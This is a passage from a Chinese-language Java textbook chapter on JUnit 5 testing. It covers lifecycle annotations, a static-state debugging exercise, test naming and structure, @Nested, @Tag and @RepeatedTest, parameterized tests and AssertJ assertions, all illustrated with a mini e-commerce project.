| **48.6 生命周期：@BeforeEach、@AfterEach、@BeforeAll、** |  |
| **@AfterAll**  | **MUST KNOW** |

## 48.6.1 四个生命周期注解

| **注解** | **执行时机** | **方法要求** | **典型用途** |
| --- | --- | --- | --- |
| @BeforeEach | 每个测试方法之前 | 实例方法 | 创建被测对象、准备新鲜的测试数据 |
| @AfterEach | 每个测试方法之后，测试失败也会执行 | 实例方法 | 删除临时文件、恢复被修改的全局设置 |
| @BeforeAll | 整个测试类开始前执行一次 | 默认必须是 static | 创建昂贵、只读的共享资源 |
| @AfterAll | 整个测试类结束后执行一次 | 默认必须是 static | 关闭共享资源 |

## 48.6.2 实测：执行顺序与“每个测试一个新实例”

| 下面的演示类在每个回调中打印一行，并用 System.identityHashCode |  区分不同的实例： |  |
| --- | --- | --- |
| **src/test/java/com/example/minimall/demo/LifecycleDemoTest.java（节选）** |  | **Java** |
| class LifecycleDemoTest { |  |  |

 LifecycleDemoTest() { System.out.println(" 构造器：新实例 " + id()); }

 @BeforeAll static void beforeAll() {

 System.out.println("@BeforeAll：整个类开始前执行一次"); }

 @BeforeEach void beforeEach(TestInfo info) { _// JUnit 自动注入当前测试的信息_ System.out.println(" @BeforeEach：准备 " + info.getDisplayName()); }

 @Test void firstTest() {

 System.out.println(" @Test firstTest，实例 " + id()); }

 @Test void secondTest() {

 System.out.println(" @Test secondTest，实例 " + id()); }

 _// @AfterEach 打印“清理”，@AfterAll 打印“整个类结束后执行一次”，此处省略_ private String id() {

 return Integer.toHexString(System.identityHashCode(this)); }

}

### 运行结果：

@BeforeAll：整个类开始前执行一次 构造器：新实例 5a5c128

 @BeforeEach：准备 firstTest()

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

`     @Test firstTest `，实例`  5a5c128 ` `   @AfterEach `：清理

 构造器：新实例`  5b6e8f77 ` `   @BeforeEach `：准备`  secondTest() `

`     @Test secondTest `，实例`  5b6e8f77 ` `   @AfterEach `：清理

`@AfterAll`：整个类结束后执行一次

两个测试使用的是**不同的实例**（ `5a5c128` 与 `5b6e8f77` ）。这是 JUnit 5 的默认生命周期 `PER_METHOD` ：每执 行一个测试方法，就新建一个测试类实例。所以 `ProductTest` 的 `keyboard` 字段在每个测试开始时都是全新 的；写成字段初始化 `private final Product keyboard = new Product(...)` 效果也一样。这正是第 14 章迷 你运行器“每个测试一个新对象”的做法。

### @BeforeAll

static 方法，整个类只执行一次

对每一个测试方法重复下面四步

### 创建测试类的新实例

执行构造器与字段初始化

### @BeforeEach

准备测试数据

### @Test

执行测试方法本身

### @AfterEach

清理，即使测试失败也会执行

全部测试方法结束后

### @AfterAll

static 方法，释放共享资源

### `beforeEach(TestInfo info)` 的参数由 JUnit 自动传入，这叫参数解析（Parameter Resolution）。 `TestInfo` 提供当前测试的显示名、标签等信息，常用于日志。

## 48.6.3 为什么 @BeforeAll 必须是 static

### `@BeforeAll` 在任何一个测试实例创建之前执行，此时还没有对象，只能调用静态方法。忘了写 `static` 时， 作者得到的真实报错是：

```
org.junit.platform.commons.JUnitException: @BeforeAll method
'void com.example.minimall.service.BeforeAllDemoTest.createValidator()' must be staticunless the test class is annotated with @TestInstance(Lifecycle.PER_CLASS).
```

### 报错给出了另一个选择：在类上加 `@TestInstance(TestInstance.Lifecycle.PER_CLASS)` ，让整个类只创建一 个实例， `@BeforeAll` 就可以是实例方法。代价是所有测试共享同一组实例字段，必须在 `@BeforeEach` 中自己 重置，否则就会出现下面调试训练中的问题。初学阶段建议保持默认的 `PER_METHOD` 。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### @BeforeAll 适合创建昂贵且只读的资源。例如 48.16.3 节通过 Bean Validation 测试 @Phone 时，创建校验 器工厂需要扫描和初始化，整个类只建一次即可：

**PhoneConstraintTest.java（节选）** **Java**

private static ValidatorFactory factory; private static Validator validator;

@BeforeAll static void createValidator() { _// 创建工厂开销较大：整个类只建一次_ factory = Validation.buildDefaultValidatorFactory();

 validator = factory.getValidator(); }

@AfterAll static void closeFactory() {

 factory.close(); }

### Validator 是线程安全、无状态的，测试之间共享它不会互相影响。

### 最佳实践 生命周期方法的使用原则

- **测试数据放在 @BeforeEach 或测试方法内部**，保证每个测试都从干净的状态开始。
- **@BeforeAll 只放昂贵且不会被测试修改的资源**，例如校验器工厂、只读的配置。
- **@AfterEach 负责撤销测试对外部世界的改动**：删除临时文件、恢复被修改的系统属性或默认时区。
- **生命周期方法要短**。如果 @BeforeEach 越写越长，说明测试准备工作太复杂，可以提取辅助方法，

### 或使用第 49 章的测试数据构建器。

### 调试训练 单独运行都通过，一起运行就失败

### 现象（Symptom）：同事给限量发券功能写了两个测试。在 IDEA 中逐个运行都是绿的， mvn test 一 起运行时却总有一个失败。被测代码如下：

**CouponIssuer.java（有 bug 的版本，节选）** **Java**

public class CouponIssuer { private static int issuedCount = 0; _// 所有 CouponIssuer 对象共享这一个变量_ private final int limit;

 _// 构造器保存 limit，此处省略_

 public String issue(long userId) { if (issuedCount \>= limit) {

 throw new IllegalStateException("优惠券已领完"); }

 issuedCount++; return "CPN-" + userId;

 } }

### 两个测试分别是： should\_countIssuedCoupons 新建一个限量 10 张的发券器，发 1 张，断言计数为 1；

### should\_reject\_when\_limitReached 新建一个限量 2 张的发券器，发 2 张后断言第 3 张被拒绝。

### 错误信息（Error Message）：一起运行（ mvn test -Dtest=CouponIssuerTest ）：

\[ERROR\] Tests run: 2, Failures: 0, Errors: 1, Skipped: 0, Time elapsed: 0.101 s \<\<\< FAILURE! -- in com.example.minimall.coupon.CouponIssuerTest

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 `[ERROR] com.example.minimall.coupon.CouponIssuerTest.should_reject_when_limitReached`
`     -- Time elapsed: 0.013 s <<< ERROR! `

` java.lang.IllegalStateException:  `优惠券已领完 `at com.example.minimall.coupon.CouponIssuer.issue(CouponIssuer.java:14)`

```
at com.example.minimall.coupon.CouponIssuerTest.should_reject_when_limitReached(    CouponIssuerTest.java:23)
```

而分别执行 `-Dtest=CouponIssuerTest#should_countIssuedCoupons` 和 - `Dtest=CouponIssuerTest#should_reject_when_limitReached` ，结果都是 `Tests run: 1, Failures: 0,` `Errors: 0, Skipped: 0` 。

**可能原因（Possible Causes）**：1. 被测代码或测试代码中有可变的 `static` 字段、单例；2. 多个测试 读写同一份外部资源（同一个文件、同一张表中的同一行数据）；3. 测试之间存在顺序依赖，后一个测 试依赖前一个测试留下的数据。

**排查过程（Investigation）**：1. 注意报错是 `Errors: 1` 而不是 `Failures` ：第 23 行是第二次 `issue` 调用，它还没走到断言就抛出了“已领完”，说明计数器在测试开始时就不是 0。2. 单独运行每个测试 都通过，说明问题出在测试之间的相互作用。3. 在被测类和测试类中搜索 `static` ，找到 `issuedCount` 。4. 还可以在测试类上临时加 `@TestMethodOrder(MethodOrderer.Random.class)` ，让执行 顺序随机化，更容易暴露顺序依赖。

**根本原因（Root Cause）**： `static` 字段属于类，不属于对象。JUnit 为每个测试新建测试类实例，也 新建了 `CouponIssuer` 对象，但都不会重置类的静态字段；而且 surefire 默认让所有测试类在同一个 JVM 中运行，静态状态会一直保留到 JVM 退出。这次 `should_countIssuedCoupons` 先执行，把计数留 在了 1，第二个测试发到第 2 张时计数已达上限。

**修复（Fix）**：

**Java**

`private` ` int issuedCount;                      `` //  `_每个发券器各自计数_

改为实例字段后，两个测试一起运行的结果是 `Tests run: 2, Failures: 0, Errors: 0, Skipped: 0` 。 真实系统中，“已发数量”需要在多台服务器之间共享，应当放在数据库或 Redis 中（第 45 章），并 通过注入的仓储对象访问，而不是放在 JVM 的静态变量里。

**预防（Prevention）**：业务代码中不使用可变的 `static` 字段；每个测试在 `@BeforeEach` 或方法内部 准备自己的数据；永远不要依赖测试的执行顺序。JUnit 默认的执行顺序是确定的，但官方有意让它“不 那么显而易见”，不要用 `@TestMethodOrder` 把测试串成流水线。

### 48.7 测试结构与命名：AAA 与 Given-When-Then MUST KNOW

### 48.7.1 AAA：准备、执行、断言

几乎所有好的单元测试都可以分成三段，称为 **AAA（Arrange-Act-Assert）**：

**Java** `@Test`

`void` `should_throw_when_stockNotEnough() {` `// Arrange`_（准备）：库存为_`  10  `_的商品，已在_`  @BeforeEach  `_中创建_

 `// Act`_（执行）：扣减_`  11  `_件_

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 `IllegalStateException e = assertThrows(IllegalStateException.class,`

`             () -> keyboard.decreaseStock(11)); ` `// Assert`_（断言）：消息正确，库存没有变化_

`     assertEquals( `"库存不足：机械键盘 剩余`  10 `，需要`  11", e.getMessage()); ` `     assertEquals(10, keyboard.getStock()); `

```
}
```

熟练之后不必写这些注释，用**空行**把三段隔开即可， `ProductTest` 就是这样做的。三条纪律：每个测试只有 **一个** Act（只调用一次被测行为）；Arrange 太长时提取辅助方法；Assert 只断言与本测试目的有关的结 果。

**通俗理解** **测试就像一份实验报告** 实验报告有固定的结构：实验条件（准备好什么材料、什么温度）、实验操作（加热到 100 度）、观察 结论（水开始沸腾）。测试也是一样：Arrange 写清条件，Act 执行一个操作，Assert 记录预期的现 象。任何人照着报告重做一遍，都应该得到同样的结论，这就是 FIRST 中的“可重复”。

### 48.7.2 Given-When-Then

**Given-When-Then** 是同一个结构的另一种说法，来自行为驱动开发（Behavior-Driven Development， BDD）：Given（假如）对应 Arrange，When（当）对应 Act，Then（那么）对应 Assert。它的优势是能 直接对应业务语言：“**假如**订单已经支付，**当**用户申请取消时，**那么**系统拒绝，并返回错误码 `ORDER_STATUS_INVALID` 。”产品经理也能读懂这句话，它可以直接写进测试的显示名。

### 48.7.3 命名：让失败的测试自己说明问题

测试失败时，你最先看到的就是它的名字。常见的三种风格：

| **风格** | **示例** | **评价** |
| --- | --- | --- |
| 驼峰描述 | `decreaseStockReducesStock` | 简短，但条件和结果混在一起 |
| `should_`结果`_when_`条件 | `should_throw_when_stockNotEnough` | 结果与条件一目了然，本章采用 |
| 中文 `@DisplayName` | `@DisplayName("`库存不足时抛出异常，库存保持不变`")` | 报告与 IDEA 中最易读，48.8 节 |

本章的约定是：**方法名用英文的** `should_xxx_when_yyy` **，需要给人看的地方再加中文** `@DisplayName` 。Java 允 许用中文作方法名，但很多团队的规范禁止非 ASCII 标识符，命令行和部分工具中显示也不稳定。无论选择 哪种风格，团队内部保持一致最重要。

### 48.7.4 一个测试只验证一个行为

“一个测试只验证一个行为”不等于“一个测试只能有一个断言”。 `should_throw_when_stockNotEnough` 有 两个断言，但它们描述的是同一个行为：库存不足时扣减失败，并且没有副作用。反过来，如果一个测试先测 扣减成功、再测扣减失败、最后测改价，它失败时你无法从名字判断是哪条规则坏了，而且前面的断言失败 后，后面的部分根本不会执行。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 48 章 测试基础与 JUnit 5 |
| --- | --- | --- |
| **最佳实践** **好的测试名本身就是需求说明** | **最佳实践** **好的测试名本身就是需求说明** | **最佳实践** **好的测试名本身就是需求说明** |
| 把一个类的所有测试名列出来，应当得到一份这个类的行为清单。 | OrderTest |  的显示名依次是：“新订 |

### 单的状态是待支付”“已支付的订单：可以发货”“已支付的订单：不能取消：错误码 ORDER\_STATUS\_INVALID，状态保持不变”“已发货的订单：确认收货后变为已完成”。某天其中一 条变红，不用打开代码就知道哪条业务规则被破坏了。

# 48.8 组织测试：@DisplayName、@Nested、@Disabled、 @Tag、@RepeatedTest SHOULD KNOW

## 48.8.1 @DisplayName：给人看的名字

### @DisplayName 可以写在测试类和测试方法上，内容可以是中文、空格、标点，它会出现在 IDEA 的测试树、

### surefire 的控制台输出和测试报告中。如果团队坚持方法名风格，也可以在类上写 @DisplayNameGeneration(DisplayNameGenerator.ReplaceUnderscores.class) ，JUnit 会把方法名中的下划线 替换成空格作为显示名。

## 48.8.2 @Nested：按场景分组

### 订单在不同状态下允许的操作不同。用 @Nested 把测试按“处于什么状态”分组，每组有自己的准备工作：

**src/test/java/com/example/minimall/entity/OrderTest.java（节选）** **Java**

@DisplayName("Order 订单") class OrderTest {

 private static final String ORDER\_NO = "20260315083000123456789";

 private Order order;

 @BeforeEach void createOrder() {

 order = new Order(ORDER\_NO, new BigDecimal("398.00")); }

 @Test @DisplayName("新订单的状态是待支付")

 void should\_bePendingPayment\_when\_created() { assertEquals(PENDING\_PAYMENT, order.getStatus());

 }

###  @Nested 

| @DisplayName(" |  |  | 已支付的订单") |
| --- | --- | --- | --- |
| class |  | WhenPaid { |  |
|  |  | @BeforeEach |  |
| void |  | pay() { |  |

 order.changeStatus(PAID); _// 先执行外层的 createOrder，再执行这里_ }

 @Test @DisplayName("不能取消：错误码 ORDER\_STATUS\_INVALID，状态保持不变") void should\_rejectCancel() {

 BusinessException e = assertThrows(BusinessException.class, () -\> order.changeStatus(CANCELLED));

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 assertEquals(ErrorCode.ORDER\_STATUS\_INVALID, e.getErrorCode()); assertEquals("订单 " + ORDER\_NO + " 不能从【已支付】变为【已取消】",

 e.getMessage()); assertEquals(PAID, order.getStatus());

 } _// “可以发货”的测试省略_

 }

 @Nested @DisplayName("已发货的订单")

 class WhenShipped { _// @BeforeEach 中依次支付、发货；“确认收货后变为已完成”的测试省略_

 @Test @Disabled("退货退款（SHIPPED -\> REFUNDED）尚未上线，见需求 MALL-128")

 @DisplayName("可以申请退货退款") void should\_refund() {

 order.changeStatus(REFUNDED);

 assertEquals(REFUNDED, order.getStatus()); }

 } }

### Order.changeStatus 沿用第 8 章的状态机规则，只是把非法流转时的异常换成了第 11 章的

### BusinessException ，错误码为全书约定的 ORDER\_STATUS\_INVALID （409）。为了让本章工程保持精简、不引 入 Web 依赖，配套源码中的 ErrorCode 沿用第 11 章用 int 保存状态码的写法。

### 要点：

- @Nested 类必须是**非静态的内部类**。它可以访问外层类的字段（ order ），执行每个嵌套测试前，JUnit 先执行外层的 @BeforeEach ，再执行内层的 @BeforeEach 。
- 嵌套可以有多层，但超过两层就很难读了。

### mvn test -Dtest=OrderTest 的运行结果（节选）：

\[INFO\] Running Order 订单 \[INFO\] Running 已发货的订单

\[WARNING\] Tests run: 3, Failures: 0, Errors: 0, Skipped: 1, Time elapsed: 0.006 s -- in 已发货的订单

\[INFO\] Running 已支付的订单 \[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.005 s

 -- in 已支付的订单 \[INFO\] Tests run: 0, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.017 s -- in Order 订单

### surefire 3.5 在控制台中直接使用显示名。外层显示 Tests run: 0 ，并不是外层的测试没有运行：控制台把

### 它计入了“已发货的订单”那一组（2 个嵌套测试 + 1 个外层测试 = 3），这是 surefire 对 @Nested 的统计 方式。XML 报告中这 5 个测试各自归属正确，总数以末尾的 Results 为准。

## 48.8.3 @Disabled：暂时跳过，并写明原因

### 上面的退货退款测试被 @Disabled 跳过，所以那一行是 \[WARNING\] 和 Skipped: 1 。使用 @Disabled 有两条 规矩：必须写明原因和跟踪编号，否则半年后没人知道它为什么被禁用；它是临时状态，功能上线时删除注 解，规则废弃时删除测试。为了让构建变绿而禁用一个失败的测试，等于关掉了火灾报警器。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

## 48.8.4 @Tag：给测试分类

### @Tag 为测试打上标签，然后按标签筛选运行。例如 48.16.1 节有一个计算 1 万行购物车的测试，比普通测试 慢，打上 slow 标签：

**PriceCalculatorTest.java（节选）** **Java**

@Test @Tag("slow")

|  | @DisplayName("1 万行的大购物车也能在 1  | 秒内算完 | ") |
| --- | --- | --- | --- |
| void | should\_finishInOneSecond\_when\_cartIsHuge |  | () { |
|  | List\<CartItem\> items = |  |  |
|  |  Collections.nCopies(10\_000,  | new | CartItem(new BigDecimal("0.01"), 1)); |

 BigDecimal payable = assertTimeout(Duration.ofSeconds(1), () -\> calculator.calculate(items, null));

 assertThat(payable).isEqualByComparingTo("100"); }

### assertTimeout 的第二个参数可以有返回值，它会把计算结果原样返回。surefire 用 groups 和

### excludedGroups 参数按标签筛选。作者实测： mvn test -Dgroups=slow 只运行这 1 个测试； mvn test - DexcludedGroups=slow 运行其余 173 个（其中 1 个被跳过）。常见的标签有 slow 、 integration 、 flaky ，第 53 章会在 CI 中利用它们分阶段运行测试。

## 48.8.5 @RepeatedTest：同一个测试重复多次

### 订单号的后 6 位是随机数，只生成一次可能恰好“碰对了”。 @RepeatedTest 让同一个测试重复执行：

**src/test/java/com/example/minimall/common/OrderNoGeneratorTest.java（节选）** **Java**

@RepeatedTest(value = 5, name = "第 {currentRepetition}/{totalRepetitions} 次：23 位纯数字") void should\_be23Digits() {

 String orderNo = generator.next(); _// 随机部分每次都不同_

 assertEquals(23, orderNo.length(), orderNo); assertTrue(orderNo.chars().allMatch(Character::isDigit), orderNo);

}

### OrderNoGenerator 就是第 18 章那个按全书约定生成 23 位订单号的类。测试报告中的显示名依次为 第 1/5

### 次：23 位纯数字 到 第 5/5 次：23 位纯数字 。 @RepeatedTest 的另一个用途是暴露不稳定的测试：48.16.4 节会把一个依赖真实时间的测试重复 1000 次，让偶发的失败现出原形。

### 注意，重复执行并不能让随机性变得“可测”。测试随机逻辑的正确方式，是像注入 Clock 一样把随机数来 源也注入进来，测试时传入固定的值（第 49 章）。

### 48.9 参数化测试 MUST KNOW

## 48.9.1 痛点：复制粘贴出来的测试

### MiniMall 的价格计算（ PriceCalculator.calculate(购物车, 折扣率) ，48.15 节给出完整实现）至少要验证

### 十几组金额：门槛两侧、恰好在门槛上、打折后越过门槛、四舍五入……如果每组都写一个 @Test 方法：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**Java**

@Test void should\_reduce30\_when\_exactly300() {

 assertEquals(new BigDecimal("270.00"), calculator.calculate(List.of(new CartItem(new BigDecimal("300.00"), 1)), null)); }

@Test void should\_notReduce\_when\_299\_99() {

 assertEquals(new BigDecimal("299.99"), calculator.calculate(List.of(new CartItem(new BigDecimal("299.99"), 1)), null)); }

_// ……再复制十几遍，每次只改两个数字_

### 这些方法的逻辑完全相同，只有数据不同。参数化测试（Parameterized Test） 把“逻辑”写一次，把“数 据”列成表格，JUnit 用每一行数据调用一次测试方法。它需要 junit-jupiter-params 模块， junit- jupiter 聚合构件和 spring-boot-starter-test 都已经包含了。

## 48.9.2 @ValueSource：一个参数，多个值

### OrderStatus.fromCode （第 8 章）应当忽略大小写和首尾空格：

**OrderStatusTest.java（节选）** **Java**

@ParameterizedTest(name = "fromCode(\\"{0}\\") 得到 PAID") @ValueSource(strings = {"PAID", "paid", " Paid "})

void should\_ignoreCaseAndSpaces(String code) { assertEquals(OrderStatus.PAID, OrderStatus.fromCode(code));

}

- 参数化测试用 **@ParameterizedTest** 代替 @Test ，再搭配一个**参数来源（Source）** 注解。
- @ValueSource 适合“只有一个参数”的情况，支持 strings 、 ints 、 longs 、 doubles 、 booleans 、

### chars 、 classes 等。例如 @ValueSource(ints = {0, -1}) 可以同时测试“数量为 0”和“数量为负 数”。

- name 是每次调用的显示名模板， {0} 表示第 1 个参数（48.9.7 节）。

## 48.9.3 @CsvSource：多个参数，写成表格

### 价格规则有三个变量：小计、折扣率、应付金额。用 @CsvSource 写成一张表：

**src/test/java/com/example/minimall/service/PriceCalculatorTest.java（节选）** **Java**

@ParameterizedTest(name = "\[{index}\] 小计 {0}，折扣率 {1} → 应付 {2}") @CsvSource(nullValues = "NONE", textBlock = """

|  # 小计,  | 折扣率 | , 应付 |
| ---: | ---: | ---: |
| 100.00, | NONE, | 100.00 |
| 299.99, | NONE, | 299.99 |
| 300.00, | NONE, | 270.00 |
| 499.99, | NONE, | 469.99 |
| 500.00, | NONE, | 440.00 |
| 100.00, | 0.85, | 85.00 |
| 19.99, | 0.95, | 18.99 |
| 0.05, | 0.90, | 0.05 |
| 333.33, | 0.90, | 270.00 |
| 600.00, | 0.80, | 450.00 |
| 100.00, | 1.00, | 100.00 |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 """) void should\_applyDiscountThenFullReduction(BigDecimal subtotal, BigDecimal rate,

 BigDecimal expected) { BigDecimal payable = calculator.calculate(oneItem(subtotal), rate);

 assertThat(payable).isEqualTo(expected); _// 数值和两位小数都要对_ }

- **每一行是一次调用**，逗号分隔的列依次传给方法参数。首尾空格会被去掉，所以可以用空格把列对齐。
- **隐式类型转换**：CSV 中都是字符串，JUnit 会自动转换成参数类型。 BigDecimal 用字符串构造器转 换， "270.00" 得到的就是精度为 2 的 270.00 ；枚举按常量名转换； Duration 按 ISO-8601 格式转换 （48.16.4 节的 PT29M59S ）。
- **null 与空字符串**：没有引号的空值会变成 null ；单引号括起来的 '' 是空字符串。 nullValues =

### "NONE" 让 NONE 也表示 null，表格中的“不打折”因此一目了然。

- **textBlock** ：Java 15 的文本块让表格可以多行书写，以 # 开头的行是注释，适合写表头和分组说明。
- oneItem(subtotal) 是测试类中的一个辅助方法，创建只有一件商品、数量为 1 的购物车。
- 用例很多时，可以把数据放进 src/test/resources 下的 CSV 文件，用 @CsvFileSource(resources = "/price-cases.csv", numLinesToSkip = 1) 读取。

### 每一行都不是随便选的，48.11 节会解释这些数字背后的用例设计方法。

### 常见错误 CSV 的值里有逗号，却没有加引号

### 错误写法：期望的错误消息是“折扣率必须在 (0, 1) 之间：1.00”，直接写进 CSV： "1.00, 折扣率必须 在 (0, 1) 之间：1.00" 。

### 后果：消息中间的逗号被当成列分隔符，这一行变成了 3 列。JUnit 默认不检查多出来的列，测试照常 运行，第二个参数只拿到了半句话。作者实测的报错是：

Expecting message to be: "折扣率必须在 (0"

but was: "折扣率必须在 (0, 1) 之间：1.00"

### 正确写法：含有逗号的值用单引号括起来： "1.00, '折扣率必须在 (0, 1) 之间：1.00'" ，迷你项目的

### CouponTest 就是这样写的。

## 48.9.4 @MethodSource：由方法生成参数

### 第 8 章说过，订单状态机“测试它只需要遍历 6 × 6 种组合”。手写 36 行 CSV 很枯燥，也容易漏，可以用 一个方法生成：

**src/test/java/com/example/minimall/entity/OrderStatusTest.java（节选）** **Java**

_/\*\* 状态图（第 8 章）中允许的 5 条流转；其余 31 种组合都必须被拒绝。 \*/_ private static final Set\<String\> ALLOWED = Set.of(

 "PENDING\_PAYMENT-\>PAID", "PENDING\_PAYMENT-\>CANCELLED", "PAID-\>SHIPPED", "PAID-\>REFUNDED", "SHIPPED-\>COMPLETED");

static Stream\<Arguments\> allTransitions() { return Arrays.stream(OrderStatus.values())

 .flatMap(from -\> Arrays.stream(OrderStatus.values()) .map(to -\> Arguments.of(from, to,

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 ALLOWED.contains(from + "-\>" + to)))); }

@ParameterizedTest(name = "{0} -\> {1}，允许：{2}") @MethodSource("allTransitions")

void should\_matchStateDiagram(OrderStatus from, OrderStatus to, boolean allowed) { assertEquals(allowed, from.canTransitionTo(to));

}

- @MethodSource("allTransitions") 指向同一个类中的**静态**方法，它返回 Stream\<Arguments\> （也可以是 List 、数组等），每个 Arguments.of(...) 是一组参数。引用其他类的方法时写完整形式，例如 "com.example.minimall.TestData#transitions" 。
- 生成的 36 个用例中，期望值来自手写的 ALLOWED 集合，而不是调用 canTransitionTo 本身。

### 开发者思维 期望值为什么不能用被测代码算出来？

### 假设写成 Arguments.of(from, to, from.canTransitionTo(to)) ，再断言 assertEquals(allowed,

### from.canTransitionTo(to)) 。这个测试永远通过，因为它只是在验证“同一个方法调用两次结果相 同”。

期望值必须来自**独立的信息源**，这个信息源通常叫**测试预言（Test Oracle）**：需求文档、状态图、产品 经理确认过的表格、手工计算的结果。 ALLOWED 集合就是第 8 章状态图的直接翻译，一行一条箭头，任 何人都能对照着图检查它。同理，48.15 节价格表中的每个期望值都应当是手工算出来的，而不是“先 运行一下程序，把输出抄进表格”——那样做只能证明程序和它自己一致。

## 48.9.5 @EnumSource：遍历枚举常量

**OrderStatusTest.java（节选）** **Java**

@ParameterizedTest(name = "终态 {0} 不能再变化") @EnumSource(value = OrderStatus.class, names = {"COMPLETED", "CANCELLED", "REFUNDED"}) void should\_neverLeaveTerminalState(OrderStatus terminal) {

 for (OrderStatus target : OrderStatus.values()) { assertFalse(terminal.canTransitionTo(target), terminal + " -\> " + target);

 } }

@ParameterizedTest(name = "{0} 不可取消") @EnumSource(value = OrderStatus.class, names = "PENDING\_PAYMENT",

 mode = EnumSource.Mode.EXCLUDE) void should\_notBeCancellable\_unlessPendingPayment(OrderStatus status) {

 assertFalse(status.isCancellable()); }

### 不写 names 时遍历全部常量； names 只选列出的常量； mode = EXCLUDE 反过来，排除列出的常量。第二个 测试的意思是“除了待支付，其他 5 个状态都不可取消”。将来新增一个状态时，它会自动被纳入测试。

## 48.9.6 @NullSource、@EmptySource、@NullAndEmptySource

### null 和空值是最常见的非法输入，JUnit 为它们准备了专门的来源，并且可以与其他来源叠加：

**OrderStatusTest.java（节选）** **Java**

@ParameterizedTest(name = "空白输入 \[{0}\] 被拒绝") @NullAndEmptySource

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

@ValueSource(strings = {" ", "\\t"}) void should\_rejectBlankCode(String code) {

 IllegalArgumentException e = assertThrows(IllegalArgumentException.class, () -\> OrderStatus.fromCode(code));

 assertEquals("订单状态不能为空", e.getMessage()); }

### 这个方法会执行 4 次： null 、 "" 、两个空格、一个制表符。 @EmptySource 不只支持字符串，还支持 List 、 Set 、 Map 和数组， PriceCalculatorTest 就用 @NullAndEmptySource 为 List\<CartItem\> 参数提供 了 null 和空列表两种购物车。

## 48.9.7 显示名与测试报告

### name 模板中常用的占位符：

| **占位符** | **含义** |
| --- | --- |
| {index} | 第几次调用，从 1 开始 |
| {0} 、 {1} …… | 第 1 个、第 2 个……参数 |
| {arguments} | 全部参数，用逗号分隔 |
| {displayName} | 方法本身的显示名 |

### surefire 默认在 XML 报告中只写 方法名(参数类型)\[序号\] ，例如 should\_applyDiscountThenFullReduction(BigDecimal, BigDecimal, BigDecimal)\[9\] ，CI 页面上看不出第 9 组数据是什么。配套工程在 pom.xml 中开启了“使用显示名”：

**pom.xml（节选）** **XML**

\<plugin\> \<groupId\>org.apache.maven.plugins\</groupId\>

 \<artifactId\>maven-surefire-plugin\</artifactId\> \<configuration\>

 \<statelessTestsetReporter implementation= "org.apache.maven.plugin.surefire.extensions.junit5.JUnit5Xml30StatelessReporter"\> \<usePhrasedTestCaseMethodName\>true\</usePhrasedTestCaseMethodName\>

 \</statelessTestsetReporter\> \</configuration\>

\</plugin\>

### target/surefire-reports/TEST-com.example.minimall.service.PriceCalculatorTest.xml 中的测试名（节

### 选，长行已折行）：

\<testcase name="should\_applyDiscountThenFullReduction(BigDecimal, BigDecimal, BigDecimal)\[8\] 小计 0.05，折扣率 0.90 → 应付 0.05" classname="满减、折扣与四舍五入" .../\>

\<testcase name="should\_applyDiscountThenFullReduction(BigDecimal, BigDecimal, BigDecimal)\[9\] 小计 333.33，折扣率 0.90 → 应付 270.00" classname="满减、折扣与四舍五入" .../\>

\<testcase name="should\_reject\_when\_cartIsNullOrEmpty(List) 购物车为 null" classname="非法输入" .../\> \<testcase name="should\_reject\_when\_cartIsNullOrEmpty(List) 购物车为 \[\]" classname="非法输入" .../\>

### NONE 在显示名中已经是转换后的 null 。IDEA 的测试树会直接按显示名逐条列出这些调用，失败的那一行一

### 眼就能认出来。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 常见错误 同时写了 @Test 和 @ParameterizedTest

### 错误写法：把普通测试改成参数化测试时，忘了删掉原来的 @Test 。

### 后果：JUnit 会把这个方法当成两种测试各执行一次。作者实测，控制台先打印 WARNING: Possible configuration error: method \[...both(int)\] resulted in multiple TestDescriptors ，然后 @Test 那一次因为没有人提供参数而报错：

org.junit.jupiter.api.extension.ParameterResolutionException: No ParameterResolver registered for parameter \[int quantity\] in method \[void com.example.minimall.service.MisuseDemoTest.both(int)\].

### 正确写法：参数化测试只写 @ParameterizedTest 和参数来源注解。

### 开发者思维 参数化测试和“在一个测试里写循环”有什么不同？

### 把 48.9.3 节那 11 组数据放进一个 @Test 方法，用 for 循环遍历也能测试，但有两个缺点：第 3 组失

### 败时循环就中断了，后面 8 组根本没有执行；报告里只有一个失败的测试，看不出是哪一组数据。参数 化测试中每组数据都是独立的测试，互不影响，报告逐条列出。

### 不过也不要什么都参数化。如果几组数据需要不同的准备步骤、不同的断言，强行塞进一张表只会让表 格充满“这一列只对某几行有意义”的占位值。逻辑相同、数据不同，用参数化；逻辑不同，写成不同 的测试方法。

### 48.10 AssertJ 流式断言 SHOULD KNOW

## 48.10.1 为什么还要一套断言

### AssertJ 是一个流式断言库， spring-boot-starter-test 已经包含它（3.27.7）。它的写法是 assertThat(实 际值).断言1().断言2() ：

**Java**

import static org.assertj.core.api.Assertions.assertThat; import static org.assertj.core.api.Assertions.assertThatThrownBy;

assertThat(payable).isEqualTo("270.00"); _// BigDecimal 可以直接与字符串比较_ assertThat(names).hasSize(3).contains("鼠标垫").doesNotContain("耳机");

assertThat(order.getStatus()).isEqualTo(OrderStatus.PAID); assertThat(orderNo).hasSize(23).startsWith("20260315").containsOnlyDigits();

### 它的优势有三个：语序自然，先写实际值，不会把期望值和实际值弄反；断言丰富，集合、字符串、异常、 BigDecimal 、日期都有专门的断言，IDEA 中输入 assertThat(x). 就能补全出可用的方法；失败信息详细， 下面这些都是作者的真实运行结果。

## 48.10.2 集合、类型与属性

**Java**

List\<String\> names = List.of("机械键盘", "鼠标垫", "数据线"); assertThat(names).hasSize(3).contains("鼠标垫")

 .containsExactly("机械键盘", "数据线", "鼠标垫");

